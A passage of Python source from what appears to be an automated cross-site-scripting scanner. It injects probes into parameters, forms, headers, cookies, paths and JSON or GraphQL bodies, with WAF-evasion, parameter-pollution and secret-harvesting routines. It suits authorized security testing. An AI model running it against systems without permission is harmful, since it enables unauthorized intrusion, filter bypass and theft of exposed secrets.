                   "yonlenmeyip govdeyi isliyor" % gate) if kind == "redirect" else (
                "yanit turu %s parametresinden aliniyor; deger html yapilinca yansima "
                "HTML olarak isleniyor" % gate) if kind == "ctype" else (
                "karakter kumesi %s parametresinden aliniyor; iso-2022-jp yapilinca "
                "sayfa o kumeyle cozuluyor" % gate)
            f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + add
        out.extend(fs)
    return out


def scan_url(client, url, payloads_list=None, blind=None, evade=False, recall=False,
             orig_blocked=None, only=None, blocked_out=None, retry=False, hpp=False,
             crlf_quick=True):
    findings = []
    blind_sent = []
    pair_cands = []
    split_cands = []
    side = {"seen": set(), "hdr": [], "hop": {}, "ctype": None, "ctgate": [], "csgate": []}
    for name in params.injectable(url):
        if only is not None and name not in only:
            continue
        mk = payloads.marker()

        def send(p, _n=name, _mk=mk):
            try:
                r = client.get(params.set_param(url, _n, p))
            except Exception:
                return None
            _note_side(side, _n, _mk, r)
            return r

        send = _drop_guard(send)
        pr = _probe_reflection(send, mk, recall, orig_blocked=orig_blocked)
        if pr is not None and retry:
            pr["retry"] = True
        if pr is not None and pr.get("why") in BLOCK_WHY:
            _WAF_T[refine.host(url)] = time.time()
            if blocked_out is not None:
                blocked_out.append(name)
        f = _build_finding(pr, "GET", url, name, mk,
                           payloads_list, send, client, evade, recall)
        if f is not None and _weak(f) and not f.get("waf_cutoff") and not _spent(send):
            tm = _repair_mode(send, mk, pr) or _strip_mode(send, mk, pr)
            if tm is not None:
                f = _tag_finding(url, name, mk, tm)
                _log_param({"mode": "tag", "status": tm["status"]}, "GET", url, name,
                           "bulgu", f, working=tm["working"])
        if f is None and not recall and not _spent(send):
            tm = (_tag_mode(send, mk, pr, payloads_list) or _sanitizer_mode(send, mk, pr)
                  or _repair_mode(send, mk, pr) or _strip_mode(send, mk, pr))
            if tm is not None:
                f = _tag_finding(url, name, mk, tm)
                _log_param({"mode": "tag", "status": tm["status"]}, "GET", url, name,
                           "bulgu", f, working=tm["working"])
        if not recall and _weak(f):
            tm = _late_modes(send, mk, pr)
            if tm is not None:
                f = _tag_finding(url, name, mk, tm)
                _log_param({"mode": "tag", "status": tm["status"]}, "GET", url, name,
                           "bulgu", f, working=tm["working"])
        if not recall and f is not None and not _weak(f) and not _spent(send):
            de = _dblesc_mode(send, mk, pr)
            if de is not None:
                f["working_payloads"] = de["working"] + [
                    x for x in f["working_payloads"] if x not in de["working"]]
        if pr is not None and pr.get("mode") == "normal" and "script" in (
                pr.get("contexts") or ()) and (pr.get("char_map") or {}).get("\\") \
                and not (f is not None and f.get("working_payloads")):
            pair_cands.append((name, pr))
        if not recall and _weak(f) and not _spent(send):
            tf = _transport_pass(client, url, name, pr, payloads_list, evade, orig_blocked,
                                 drops=send.drops)
            if tf is not None and (f is None or not _weak(tf)):
                f = tf
        if f is None and not recall and not _spent(send):
            cl = _clobber_probe(send, mk, pr)
            if cl is not None:
                f = _clobber_finding("GET", url, name, mk, cl)
                _log_param({"mode": "clobber", "status": cl["status"]}, "GET", url, name,
                           "bulgu", f, working=[])
        if _weak(f) and pr is not None and pr.get("mode") != "dead" \
                and (pr.get("contexts") or pr.get("reflections")) and not _spent(send):
            sf = _subscript_pass(client, url, name, send, payloads_list, evade, recall)
            if sf is not None and (f is None or not _weak(sf)):
                f = sf
        f = _drop_finding(f, pr, "GET", url, name, mk, send)
        if pr is not None and pr.get("mode") == "normal" and "html" in (
                pr.get("contexts") or ()) and (pr.get("char_map") or {}).get("<") \
                and not (f is not None and f.get("working_payloads")):
            split_cands.append(name)
        if f is not None:
            findings.append(f)
        elif hpp:
            for order in ("last", "first"):
                mk2 = payloads.marker()

                def hsend(p, _n=name, _o=order):
                    try:
                        return client.get(params.set_param_pollute(url, _n, p, _o))
                    except Exception:
                        return None

                f2 = _build_finding(_probe_reflection(hsend, mk2, recall,
                                                      orig_blocked=orig_blocked),
                                    "GET", url, name, mk2, payloads_list, hsend,
                                    client, evade, recall)
                if f2 is not None:
                    f2["hpp"] = order
                    f2["how"] = (f2.get("how") or "reflected") + "+hpp-" + order
                    f2["note"] = ((f2.get("note") + "; ") if f2.get("note") else "") + \
                        "HTTP parametre kirliligi: ayni parametre iki kez, enjeksiyon %s" % (
                            "ilk deger" if order == "first" else "son deger")
                    findings.append(f2)
                    break
        if blind and send(blind) is not None:
            blind_sent.append({"url": url, "param": name})
    if only is None and not recall and not _STOP.is_set():
        if HEADER_CRLF and crlf_quick:
            for n in side["hdr"][:HEADER_CRLF_PARAMS]:
                findings.extend(crlf_mod.scan_crlf(client, url, only=(n,), quick=True))
        cs0 = transport.charset_of(side.get("ctype") or "")
        if UNMASK and (side["hop"] or side["ctgate"] or side["csgate"]
                       or "html" not in (side.get("ctype") or "html").lower()
                       or (cs0 and any(unquote(_orig_value(url, g) or "").strip().lower() == cs0
                                       for g in params.injectable(url)))):
            findings.extend(_unmask_pass(client, url, side, findings, payloads_list, evade,
                                         orig_blocked))
    if len(pair_cands) >= 2 and not recall:
        f = _pair_mode(client, url, pair_cands[:3])
        if f is not None:
            drop = (f["param"],) + tuple(f["companion"])
            findings = [x for x in findings if x.get("working_payloads")
                        or x.get("param") not in drop]
            findings.append(f)
    if len(split_cands) >= 2 and only is None and not recall:
        f = _split_pair(client, url, split_cands)
        if f is not None:
            drop = (f["param"],) + tuple(f["companion"])
            findings = [x for x in findings if x.get("working_payloads")
                        or x.get("param") not in drop]
            findings.append(f)
    if findings and only is None and not recall:
        findings.extend(_csp_pair(client, url, findings))
    if not findings and only is None and not recall and NAME_SCAN:
        f = _scan_param_name(client, url, payloads_list, evade, orig_blocked)
        if f is not None:
            findings.append(f)
    return findings, blind_sent


NAME_SCAN = True


def _scan_param_name(client, url, payloads_list, evade, orig_blocked):
    mk = payloads.marker()

    def send(p):
        try:
            return client.get(params.set_param(url, params.NAME_SLOT, p))
        except Exception:
            return None

    first = send(mk)
    try:
        if first is None or mk not in (first.text or ""):
            return None
    except Exception:
        return None
    pr = _probe_reflection(send, mk, False, allow_shape=False, orig_blocked=orig_blocked)
    f = _build_finding(pr, "GET", url, params.NAME_SLOT, mk, payloads_list, send, client,
                       evade, False)
    if f is not None:
        f["how"] = (f.get("how") or "reflected") + "+param-name"
        f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + \
            "enjeksiyon parametre ADINDA (deger degil)"
    return f


def _option_values(client, action, fields, name, values, opts, multipart):
    from . import crawl as _crawl
    if not opts:
        return values
    mk = payloads.marker()

    def lands(v):
        body = {f: (mk if f == name else _field_default(f, v)) for f in fields}
        try:
            r = client.post(action, body, multipart=multipart)
        except Exception:
            return False
        return r is not None and mk in (getattr(r, "text", "") or "")

    if lands(values):
        return values
    tried = 0
    for oname, ovals in opts.items():
        if oname == name or oname not in fields:
            continue
        for ov in ovals[:_crawl.OPTION_MAX]:
            if not ov or ov == (values or {}).get(oname):
                continue
            if tried >= _crawl.VARIANT_MAX:
                return values
            tried += 1
            alt = dict(values or {})
            alt[oname] = ov
            if lands(alt):
                return alt
    return values


def _follow_forms(client, r, steps, skip):
    from . import crawl as _crawl
    for _ in range(steps):
        if r is None:
            return None
        nf = _crawl.next_form(getattr(r, "text", "") or "", getattr(r, "url", None) or skip[0],
                              skip)
        if nf is None:
            return r
        try:
            if nf["method"] == "post":
                r = client.post(nf["action"], nf["values"])
            else:
                target = nf["action"].split("?")[0]
                for k, v in nf["values"].items():
                    target = params.add_param(target, k, v)
                r = client.get(target)
        except Exception:
            return None
    return r


def _form_depths(client, send, action, fields):
    from . import crawl as _crawl
    mk = payloads.marker()
    r = send(mk)
    out = []
    if r is None:
        return out
    skip = (action, tuple(sorted(fields)))
    for depth in range(1, _crawl.FORM_CHAIN_MAX + 1):
        nxt = _follow_forms(client, r, 1, skip)
        if nxt is None or nxt is r:
            break
        r = nxt
        if mk in (getattr(r, "text", "") or ""):
            out.append(depth)
    return out


def _chained(client, send, action, fields, chain):
    skip = (action, tuple(sorted(fields)))

    def csend(p):
        return _follow_forms(client, send(p), chain, skip)
    return csend


def scan_form(client, action, fields, payloads_list=None, blind=None, evade=False,
              json_body=False, multipart=False, values=None, recall=False, files=None,
              page=None, options=None):
    findings = []
    blind_sent = []
    if page and not json_body:
        from . import crawl as _crawl
        fresh = _crawl.fresh_values(client, page, action, fields)
        if fresh:
            values = dict(values or {})
            values.update(fresh)
    opts = dict(options or {})
    if values and "\x00options" in values:
        values = dict(values)
        opts.update(values.pop("\x00options"))
    method = "POST-JSON" if json_body else "POST"
    for name in ([] if json_body else list(files or [])):
        mk = payloads.marker()

        def fsend(p, _n=name):
            body = {f: _field_default(f, values) for f in fields}
            try:
                return client.post_file(action, body, _n, p)
            except Exception:
                return None

        pr = _probe_reflection(fsend, mk, recall, allow_shape=False)
        f = _build_finding(pr, "POST", action, name, mk,
                           payloads_list, fsend, client, evade, recall)
        if f is not None:
            f["form_fields"] = list(fields)
            f["form_values"] = {n: _field_default(n, values) for n in fields}
            f["multipart"] = True
            f["file_field"] = True
            f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + \
                ("yuklenen dosyanin ADI yanita yaziliyor; kurban bu adla dosya yuklemeye "
                 "ikna edilmeli ya da ad saklanip baskasina gosteriliyor olmali")
            findings.append(f)
    for name in fields:
        mk = payloads.marker()
        vals = values if json_body else _option_values(client, action, fields, name,
                                                       values, opts, multipart)

        def send(p, _n=name, vals=vals):
            payload_body = {f: (p if f == _n else _field_default(f, vals))
                            for f in fields}
            try:
                if json_body:
                    return client.post_json(action, payload_body)
                return client.post(action, payload_body, multipart=multipart)
            except Exception:
                return None

        chain = 0
        base_send = send
        send = _drop_guard(send)
        pr = _probe_reflection(send, mk, recall)
        f = _build_finding(pr, method, action, name, mk,
                           payloads_list, send, client, evade, recall)
        if f is not None and _weak(f) and not f.get("waf_cutoff") and not _spent(send):
            tm = _repair_mode(send, mk, pr) or _strip_mode(send, mk, pr)
            if tm is not None:
                f = _tag_finding(action, name, mk, tm, method)
                _log_param({"mode": "tag", "status": tm["status"]}, method, action, name,
                           "bulgu", f, working=tm["working"])
        if f is None and not recall and not _spent(send):
            tm = (_tag_mode(send, mk, pr, payloads_list) or _sanitizer_mode(send, mk, pr)
                  or _repair_mode(send, mk, pr) or _strip_mode(send, mk, pr))
            if tm is not None:
                f = _tag_finding(action, name, mk, tm, method)
                _log_param({"mode": "tag", "status": tm["status"]}, method, action, name,
                           "bulgu", f, working=tm["working"])
        if not recall and _weak(f):
            tm = _late_modes(send, mk, pr)
            if tm is not None:
                f = _tag_finding(action, name, mk, tm, method)
                _log_param({"mode": "tag", "status": tm["status"]}, method, action, name,
                           "bulgu", f, working=tm["working"])
        if not recall and not json_body and _weak(f) and not _spent(send):
            def mk_send(spec, _n=name, vals=vals, chain=chain):
                def tsend(p):
                    body = {x: (transport.field(spec, p) if x == _n
                                else _field_default(x, vals)) for x in fields}
                    try:
                        r = client.post(action, body, multipart=multipart)
                    except Exception:
                        return None
                    return _follow_forms(client, r, chain, (action, tuple(sorted(fields))))
                return tsend
            tf = _transport_pass(client, action, name, pr, payloads_list, evade, None,
                                 mk_send=mk_send, method=method,
                                 orig=_field_default(name, vals), form=True,
                                 drops=send.drops)
            if tf is not None and (f is None or not _weak(tf)):
                f = tf
        if f is None and not recall and not json_body and not _spent(send):
            cl = _clobber_probe(send, mk, pr)
            if cl is not None:
                f = _clobber_finding(method, action, name, mk, cl)
                _log_param({"mode": "clobber", "status": cl["status"]}, method, action,
                           name, "bulgu", f, working=[])
        if (f is None or _weak(f)) and not recall and not json_body and not _spent(send):
            for depth in _form_depths(client, base_send, action, fields):
                csend = _drop_guard(_chained(client, base_send, action, fields, depth))
                mk2 = payloads.marker()
                pr2 = _probe_reflection(csend, mk2, recall)
                f2 = _build_finding(pr2, method, action, name, mk2, payloads_list, csend,
                                    client, evade, recall)
                if f2 is not None and (f is None or not _weak(f2)):
                    f, chain, send, pr, mk = f2, depth, csend, pr2, mk2
                    if not _weak(f2):
                        break
        f = _drop_finding(f, pr, method, action, name, mk, send)
        if f is not None:
            f["form_fields"] = list(fields)
            f["form_values"] = {n: _field_default(n, vals) for n in fields}
            f["multipart"] = bool(multipart)
            if chain:
                f["form_chain"] = chain
                f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + \
                    ("cok adimli form: deger gonderimden sonraki %d. adimda yanita "
                     "yaziliyor" % chain)
            findings.append(f)
        if blind and send(blind) is not None:
            blind_sent.append({"url": action, "param": name, "method": method})
    return findings, blind_sent


REFLECT_HEADERS = ("Referer", "User-Agent", "X-Forwarded-For", "X-Forwarded-Host",
                   "Origin", "True-Client-IP", "X-Real-IP", "X-Api-Version",
                   "From", "X-Wap-Profile")

COOKIE_NAMES = ("xpars", "lang", "language", "locale", "theme", "ref", "redirect",
                "returnurl", "next", "url", "view", "q", "search", "country",
                "currency", "sid", "user", "username")


def _session_cookie_map(client):
    jar = {}
    try:
        hdr = client.session.headers.get("Cookie")
    except Exception:
        hdr = None
    if hdr:
        for part in hdr.split(";"):
            if "=" in part:
                k, val = part.strip().split("=", 1)
                jar[k.strip()] = val.strip()
    try:
        for c in client.session.cookies:
            jar[c.name] = c.value
    except Exception:
        pass
    return jar


def _bust(url):
    return params.add_param(url, "xpcb", uuid.uuid4().hex[:10])


def _header_probe_value(hname, probe, wrap_kind=None):
    return transport.header_value(hname, probe, wrap_kind)


def scan_headers(client, url, payloads_list=None, evade=False, cookie_probe=True,
                 recall=False):
    findings = []
    for hname in REFLECT_HEADERS:
        mk = payloads.marker()

        def send(p, _h=hname):
            try:
                return client.get(_bust(url), headers={_h: _header_probe_value(_h, p)})
            except Exception:
                return None

        f = _build_finding(_probe_reflection(send, mk, recall, allow_shape=False),
                           "HEADER", url, hname, mk,
                           payloads_list, send, client, evade, recall)
        if f is not None:
            findings.append(f)
        if hname == "Referer":
            mk = payloads.marker()

            def rsend(p):
                try:
                    return client.get(_bust(url), headers={
                        "Referer": _header_probe_value("Referer", p, "refq")})
                except Exception:
                    return None

            rf = _build_finding(_probe_reflection(rsend, mk, recall, allow_shape=False),
                                "HEADER", url, "Referer", mk,
                                payloads_list, rsend, client, evade, recall)
            if rf is not None:
                rf["header_wrap"] = "refq"
                rf["note"] = ((rf.get("note") + "; ") if rf.get("note") else "") + \
                    ("Referer adresindeki sorgu parametresi cozulup yaziliyor; saldirgan "
                     "sayfasi referrer ilkesini unsafe-url yapip kurbani yonlendirir")
                if f is not None and not _weak(rf) and f in findings:
                    findings.remove(f)
                findings.append(rf)
    if cookie_probe:
        session_cookies = _session_cookie_map(client)
        for cname in COOKIE_NAMES:
            mk = payloads.marker()

            def csend(p, _c=cname):
                merged = dict(session_cookies)
                merged[_c] = p
                hdr = "; ".join("%s=%s" % (k, v) for k, v in merged.items())
                try:
                    return client.get(_bust(url), headers={"Cookie": hdr}, cookies=merged)
                except Exception:
                    return None

            f = _build_finding(_probe_reflection(csend, mk, recall, allow_shape=False),
                               "COOKIE", url,
                               "Cookie:" + cname, mk, payloads_list, csend, client,
                               evade, recall)
            if f is not None:
                findings.append(f)
    return findings


def scan_json_template(client, action, template, payloads_list=None, evade=False,
                       recall=False):
    from . import jsontpl
    findings = []
    for path in jsontpl.leaves(template):
        mk = payloads.marker()

        def send(p, _pp=path):
            try:
                return client.post_json(action, jsontpl.set_at(template, _pp, p))
            except Exception:
                return None

        pname = ".".join(str(k) for k in path) or "(root)"
        f = _build_finding(_probe_reflection(send, mk, recall), "POST-JSON", action, pname,
                           mk, payloads_list, send, client, evade, recall)
        if f is not None:
            f["json_template"] = template
            f["json_path"] = list(path)
            findings.append(f)
    return findings, []


_PATH_SEEN = set()


def _path_route_new(url, idx, segs):
    key = (_origin(url), idx, tuple(s for i, s in segs if i != idx))
    with _PATH_FUTILE_LOCK:
        if key in _PATH_SEEN:
            return False
        _PATH_SEEN.add(key)
    return True


def scan_path(client, url, payloads_list=None, evade=False, recall=False, leaf_only=False,
              dedupe=False):
    findings = []
    segs = params.path_segments(url)
    for idx, seg in segs:
        if leaf_only and idx != segs[-1][0]:
            continue
        if dedupe and not _path_route_new(url, idx, segs):
            continue
        mk = payloads.marker()

        def send(p, _i=idx):
            try:
                return client.get(params.set_path_segment(url, _i, quote(p, safe="")))
            except Exception:
                return None

        f = _build_finding(_probe_reflection(send, mk, recall), "PATH", url,
                           "path[%d]:%s" % (idx, seg), mk, payloads_list, send,
                           client, evade, recall)
        if f is not None:
            f["path_index"] = idx
            findings.append(f)
    return findings


GRAPHQL_JSON_CONTEXTS = ("json_reflection", "encoded")


def scan_graphql(client, action, query, variables=None, payloads_list=None, evade=False,
                 recall=False):
    from . import jsontpl
    variables = variables if variables is not None else {}
    template = {"query": query, "variables": variables}
    leaves = [p for p in jsontpl.leaves(template) if p and p[0] == "variables"]
    if not leaves:
        leaves = [("query",)]
    findings = []
    for path in leaves:
        mk = payloads.marker()

        def send(p, _pp=path):
            try:
                return client.post_json(action, jsontpl.set_at(template, _pp, p))
            except Exception:
                return None

        pname = ".".join(str(k) for k in path)
        f = _build_finding(_probe_reflection(send, mk, recall), "GRAPHQL", action, pname,
                           mk, payloads_list, send, client, evade, recall)
        if f is not None:
            f["json_template"] = template
            f["json_path"] = list(path)
            if f["context"] in GRAPHQL_JSON_CONTEXTS:
                f["severity"] = "medium"
                f["how"] = "reflected-json"
            findings.append(f)
    return findings, []


CSTI_PROBES = (("{{1337*1337}}", "1787569"), ("${1331*1333}", "1774223"))


def scan_csti(client, url):
    findings = []
    for name in params.injectable(url):
        mk = payloads.marker()
        for expr, res in CSTI_PROBES:
            val = mk + expr
            try:
                resp = client.get(params.set_param(url, name, val))
            except Exception:
                continue
            if waf.blocked(resp):
                continue
            try:
                body = resp.text
            except Exception:
                continue
            if (mk + res) in body and (mk + expr) not in body:
                findings.append({
                    "url": url, "param": name, "method": "CSTI-GET",
                    "context": "template", "contexts": ["template"],
                    "char_map": "", "status": resp.status_code,
                    "payload": expr, "working_payloads": [],
                    "evidence": detect.evidence(body, mk + res),
                    "severity": "high", "how": "template-eval",
                    "verified": False,
                })
                break
    return findings


_LIB_JS_RE = re.compile(
    r"(?:^|/)(?:jquery|jquery-ui|jquery\.min|bootstrap|popper|lodash|underscore|moment|"
    r"react(?:-dom)?|vue|angular(?:js)?|d3|chart|gtag|analytics|gtm|fbevents|hotjar|"
    r"recaptcha|polyfill|modernizr|swiper|slick|select2|fontawesome|all\.min)"
    r"[\w.\-]*\.js(?:$|\?)", re.IGNORECASE)
_LIB_HOSTS = ("googletagmanager.com", "google-analytics.com", "www.google.com",
              "www.gstatic.com", "connect.facebook.net", "static.hotjar.com",
              "cdn.cookielaw.org", "consent.cookiebot.com", "platform.twitter.com",
              "www.youtube.com", "maps.googleapis.com")


def _skip_js(jsurl):
    parts = refine.safe_split(jsurl)
    h = (parts.hostname or "").lower()
    if any(h == x or h.endswith("." + x) for x in _LIB_HOSTS):
        return True
    return bool(_LIB_JS_RE.search(parts.path or ""))


def _src_flags(text):
    t = text or ""
    return ("location.pathname" in t, "document.referrer" in t,
            tuple(domtaint.mine_origin_hints(t)))


def _html_like(resp, body):
    try:
        ct = (resp.headers.get("Content-Type") or "").lower()
    except Exception:
        ct = ""
    first = (body or "").lstrip()[:1]
    if first in ("{", "["):
        return False
    if "html" in ct or "xml" in ct:
        return True
    if ct:
        return False
    head = (body or "")[:2048].lower()
    return "<html" in head or "<script" in head or "<!doctype html" in head


_FRAMEWORK_ATTR_RE = re.compile(r"\b(ng-app|data-ng-app|ng-controller|v-html|v-bind|x-data|"
                                r"data-reactroot|ng-bind-html|hx-get|hx-post)\b", re.IGNORECASE)
_CODE_SHAPE_RE = re.compile(r"\"(?:\\.|[^\"\\\n])*\"|'(?:\\.|[^'\\\n])*'|`[^`]*`|\d+|\s+")


def _dom_pass(client, urls, pages_out=None, max_js=12):
    from .state import dom_key
    out = []
    seen_pages = set()
    seen_js = {}
    seen_hits = set()
    for u in urls:
      try:
        parts = refine.safe_split(u)
        key = (parts.hostname, parts.path, (parts.fragment or "").split("?")[0])
        if key in seen_pages:
            continue
        seen_pages.add(key)
        try:
            mresp = client.get(u.split("#")[0])
            mbody = mresp.text
        except Exception:
            continue
        if not _html_like(mresp, mbody):
            continue
        names = domtaint.mine_param_names(mbody)
        flags = _src_flags(mbody)
        hits = detect.dom_findings(mbody)
        if not hits:
            hits = detect.dom_findings_combined(mbody)
        hits = hits + detect.dom_inline_findings(mbody)
        hits = hits + detect.dom_taint_findings(" ; ".join(detect.SCRIPT_RE.findall(mbody)))
        n_js = 0
        sig_parts = []
        for src in detect.script_srcs(mbody):
            jsurl = refine.safe_join(u, src)
            if not jsurl or not jsurl.startswith("http"):
                continue
            sig_parts.append(jsurl.split("?")[0].split("#")[0])
            if _skip_js(jsurl):
                continue
            if n_js >= max_js:
                break
            n_js += 1
            if jsurl in seen_js:
                cached = seen_js[jsurl]
            else:
                try:
                    js = client.get(jsurl).text
                except Exception:
                    seen_js[jsurl] = ([], [], (False, False, ()))
                    continue
                jh = []
                for h in detect.dom_findings_js(js) + detect.dom_taint_findings(js):
                    h = dict(h)
                    h["script"] = jsurl
                    jh.append(h)
                cached = (jh, domtaint.mine_param_names(js), _src_flags(js))
                seen_js[jsurl] = cached
            hits.extend(dict(h) for h in cached[0])
            for n in cached[1]:
                if n not in names:
                    names.append(n)
            flags = (flags[0] or cached[2][0], flags[1] or cached[2][1],
                     tuple(dict.fromkeys(flags[2] + cached[2][2]))[:4])
        if pages_out is not None:
            inline = sorted(set(str(h.get("sources")) + str(h.get("sinks"))
                                for h in hits if not h.get("script")))
            code = _CODE_SHAPE_RE.sub("", " ; ".join(detect.SCRIPT_RE.findall(mbody)))[:200000]
            code += "#" + ",".join(sorted(set(m.lower() for m in _FRAMEWORK_ATTR_RE.findall(mbody))))
            sig = hashlib.md5(("|".join(sorted(set(sig_parts))) + "#"
                               + "|".join(inline) + "#" + code).encode("utf-8", "replace")
                              ).hexdigest()[:12]
            pages_out.append({"url": u, "params": names[:60], "path_src": flags[0],
                              "ref_src": flags[1], "origin_hints": list(flags[2]),
                              "lead": len(hits), "sig": sig})
        best = {}
        order = []
        for h in hits:
            key = (tuple(h.get("sources", [])), tuple(h.get("sinks", [])),
                   h.get("script"))
            how = h.get("how") or "static-sink-lead"
            prev = best.get(key)
            if prev is None:
                best[key] = h
                order.append(key)
            elif (prev.get("how") or "static-sink-lead") == "static-sink-lead" \
                    and how != "static-sink-lead":
                best[key] = h
        for key in order:
            h = dict(best[key])
            h["url"] = u
            h["verified"] = False
            h["severity"] = "info"
            h["how"] = h.get("how") or "static-sink-lead"
            h["params"] = names[:60]
            dk = dom_key(h)
            if dk is not None:
                if dk in seen_hits:
                    continue
                seen_hits.add(dk)
            out.append(h)
      except Exception:
          continue
    return out


def _host(url):
    return (refine.safe_split(url).hostname or "").lower()


_PATH_FUTILE = {}
_PATH_FUTILE_LOCK = threading.Lock()
_STOP = threading.Event()


def _origin(url):
    p = refine.safe_split(url)
    return "%s://%s" % (p.scheme, p.netloc)


def _path_scan_futile(client, url):
    origin = _origin(url)
    with _PATH_FUTILE_LOCK:
        if origin in _PATH_FUTILE:
            return _PATH_FUTILE[origin]
    mk = payloads.marker()
    try:
        r = client.get(origin + "/" + quote(detect.probe_value(mk), safe=""))
    except Exception:
        r = None
    futile = False
    if r is not None:
        try:
            body = r.text
        except Exception:
            body = ""
        if mk in body:
            surv = detect.char_survival(body, mk)
            futile = not any(surv.get(c) for c in "<>\"'")
    with _PATH_FUTILE_LOCK:
        _PATH_FUTILE[origin] = futile
    return futile


def spray_order(urls):
    buckets = {}
    order = []
    for u in urls:
        h = _host(u)
        if h not in buckets:
            buckets[h] = []
            order.append(h)
        buckets[h].append(u)
    out = []
    idx = 0
    remaining = True
    while remaining:
        remaining = False
        for h in order:
            b = buckets[h]
            if idx < len(b):
                out.append(b[idx])
                remaining = True
        idx += 1
    return out


def cap_per_host(urls, n):
    if not n or n <= 0:
        return list(urls)
    by_host = {}
    order = []
    for u in urls:
        h = _host(u)
        if h not in by_host:
            by_host[h] = []
            order.append(h)
        by_host[h].append(u)
    keep = set()
    for h in order:
        lst = by_host[h]
        withq = [u for u in lst if "?" in u]
        without = [u for u in lst if "?" not in u]
        keep.update((withq + without)[:n])
    return [u for u in urls if u in keep]


def dedup_findings(findings):
    out = []
    seen = {}
    for f in findings:
        key = (f.get("method"), f["url"], f["param"], f["context"])
        if key in seen:
            ex = seen[key]
            merged = list(ex.get("working_payloads", []))
            for p in f.get("working_payloads", []):
                if p not in merged:
                    merged.append(p)
            ex["working_payloads"] = merged[:20]
            continue
        seen[key] = f
        out.append(f)
    return out


def harvest_pass(client, urls, cap=40):
    agg = {"secrets": [], "endpoints": [],
           "candidates": {"lfi": [], "rce": [], "sqli": [], "xss": []}}
    seen = set()
    count = 0
    for u in urls:
        if count >= cap:
            break
        try:
            parts = refine.safe_split(u)
            key = (parts.hostname, parts.path)
        except Exception:
            continue
        if key in seen:
            continue
        seen.add(key)
        count += 1
        try:
            body = client.get(u).text
        except Exception:
            continue
        harvest.merge(agg, harvest.scan(body))
        for src in detect.script_srcs(body)[:8]:
            jsurl = refine.safe_join(u, src)
            if not jsurl:
                continue
            try:
                js = client.get(jsurl).text
            except Exception:
                continue
            harvest.merge(agg, harvest.scan(js))
    return agg


def _has_params(u):
    try:
        q = refine.safe_split(u).query
    except Exception:
        return False
    if not q:
        return False
    try:
        return bool(parse_qsl(q, keep_blank_values=True))
    except Exception:
        return False


def harvest_collect(client, urls, permitted=None, cap=40):
    agg = {"secrets": [], "endpoints": [],
           "candidates": {"lfi": [], "rce": [], "sqli": [], "xss": []}}
    inject = []
    inj_seen = set()
    seen = set()
    count = 0

    def consider(base, raw):
        ju = refine.safe_join(base, raw)
        if not ju:
            return
        parts = refine.safe_split(ju)
        if (parts.scheme or "").lower() not in ("http", "https"):
            return
        if permitted is not None and not permitted(ju):
            return
        if not _has_params(ju):
            return
        k = (parts.hostname, parts.path, parts.query)
        if k in inj_seen:
            return
        inj_seen.add(k)
        inject.append(ju)

    for u in urls:
        if count >= cap:
            break
        try:
            parts = refine.safe_split(u)
            key = (parts.hostname, parts.path)
        except Exception:
            continue
        if key in seen:
            continue
        seen.add(key)
        count += 1
        try:
            body = client.get(u).text
        except Exception:
            continue
        sc = harvest.scan(body)
        harvest.merge(agg, sc)
        for e in sc.get("endpoints", []):
            consider(u, e)
        for src in detect.script_srcs(body)[:8]:
            jsurl = refine.safe_join(u, src)
            if not jsurl:
                continue
            try:
                js = client.get(jsurl).text
            except Exception:
                continue
            sj = harvest.scan(js)
            harvest.merge(agg, sj)
            for e in sj.get("endpoints", []):
                consider(u, e)
    return agg, inject


def _waf_retry(client, pending, wait_s, result, stats, state, payloads_list, evade, recall,
               prefilter, on_update, seen_t=None):
    if not pending:
        return
    for u, w in (seen_t or {}).items():
        h = refine.host(u)
        if w > _WAF_T.get(h, 0.0):
            _WAF_T[h] = w
    by_host = {}
    for u in pending:
        by_host.setdefault(refine.host(u), []).append(u)
    rl = runlog.get()
    rl.event("waf-yeniden", sayi=sum(len(v) for v in pending.values()), url=len(pending),
             host=len(by_host),
             bekleme=round(max(0.0, max(_WAF_T.get(h, 0.0) for h in by_host) + wait_s
                               - time.time()), 1))
    while by_host and not _STOP.is_set():
        h = min(by_host, key=lambda x: _WAF_T.get(x, 0.0))
        ready = _WAF_T.get(h, 0.0) + wait_s
        if ready > time.time():
            time.sleep(min(1.0, ready - time.time()))
            continue
        for u in sorted(by_host.pop(h)):
            if _STOP.is_set():
                return
            _retry_one(client, u, pending[u], result, stats, state, payloads_list, evade,
                       recall, prefilter, on_update)


def _retry_one(client, u, names, result, stats, state, payloads_list, evade, recall,
               prefilter, on_update):
    names = set(names)
    orig_blocked = None
    kind = None
    if prefilter:
        try:
            resp = client.get(u)
            orig_blocked = waf.blocked(resp)
            if orig_blocked:
                try:
                    body = resp.text
                except Exception:
                    body = ""
                kind = _block_kind(resp, body, True)
        except Exception:
            orig_blocked = None
    still = []
    finds = []
    if orig_blocked:
        still = sorted(names)
        for name in still:
            runlog.get().event("param", m="GET", u=u, p=name, karar=kind, neden=kind,
                               kod=getattr(resp, "status_code", None), tekrar=True,
                               ozgun_engelli=True)
            stats.setdefault("waf_blocked_params", []).append({"url": u, "param": name})
    else:
        finds, _ = scan_url(client, u, payloads_list, None, evade, recall,
                            orig_blocked=orig_blocked, only=names, blocked_out=still,
                            retry=True)
    stats["waf_retry"] += len(names)
    stats["waf_retry_still"] += len(still)
    result["findings"].extend(finds)
    if state is not None:
        try:
            state.mark("RETRY GET " + str(u), finds)
        except Exception:
            pass
    if finds and on_update is not None:
        try:
            on_update(result)
        except Exception:
            pass


def _net_up(client, state, failed):
    bad = {_host(u) for u in failed}
    seen = set()
    for k in sorted(state.done):
        if not str(k).startswith("GET "):
            continue
        u = str(k)[4:]
        h = _host(u)
        if not h or h in bad or h in seen:
            continue
        seen.add(h)
        try:
            if client.get(u) is not None:
                return True
        except Exception:
            pass
        if len(seen) >= 2:
            break
    return False


def _last_chance_get(client, url):
    old = getattr(client, "timeout", 10.0)
    try:
        client.timeout = max(old * 3, 30.0)
        for _ in range(2):
            try:
                r = client.get(url)
            except Exception:
                r = None
            if r is not None:
                return r
        return None
    finally:
        client.timeout = old


def _net_fail_limit(client, state, items, failed, get_ok, stats,
                    payloads_list=None, evade=False, recall=False):
    from .state import NET_FAIL_MAX, job_key
    if not get_ok and not _net_up(client, state, failed):
        runlog.get().event("ag-yok", hedef=len(items))
        return
    for item in items:
        k = job_key("GET", item)
        try:
            if state.mark_netfail(k) >= NET_FAIL_MAX:
                reached = _last_chance_get(client, item) is not None
                if reached and payloads_list is not None:
                    try:
